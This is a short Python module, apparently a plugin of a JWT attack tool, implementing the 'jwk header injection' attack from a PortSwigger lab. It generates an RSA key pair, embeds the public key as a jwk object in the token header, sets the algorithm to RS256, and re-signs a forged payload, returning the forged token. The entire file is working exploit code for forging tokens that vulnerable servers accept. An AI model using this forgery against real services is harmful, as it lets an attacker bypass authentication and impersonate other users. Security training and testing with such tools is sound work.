"""D. jwk header injection (PortSwigger Lab 4).

Embed our own public key as a `jwk` object inside the JWT header and sign with
the matching private key. A server that trusts the embedded key verifies happily.
"""
from __future__ import annotations

from .. import keys as K
from ..jwt_codec import JWT
from .base import Attack, Candidate, Context


class JwkInjection(Attack):
    name = "jwk-injection"
    description = "Embed attacker JWK in header; sign with attacker private key."

    def applicable(self, jwt: JWT, ctx: Context) -> bool:
        # applies whenever the token is RSA-signed (or unknown asym)
        return jwt.alg.upper().startswith(("RS", "PS")) or jwt.alg == ""

    def forge(self, jwt: JWT, ctx: Context) -> list[Candidate]:
        priv = K.gen_rsa()
        kid = K.new_kid()
        jwk = K.rsa_public_jwk(priv.public_key(), kid=kid)

        header = dict(jwt.header)
        header["alg"] = "RS256"
        header["kid"] = kid
        header["jwk"] = jwk

        forged = JWT(header=header, payload=self._payload(jwt, ctx))
        token = forged.resign(alg="RS256", key=priv)
        return [Candidate(token=token, attack=self.name, note=f"embedded jwk kid={kid}")]
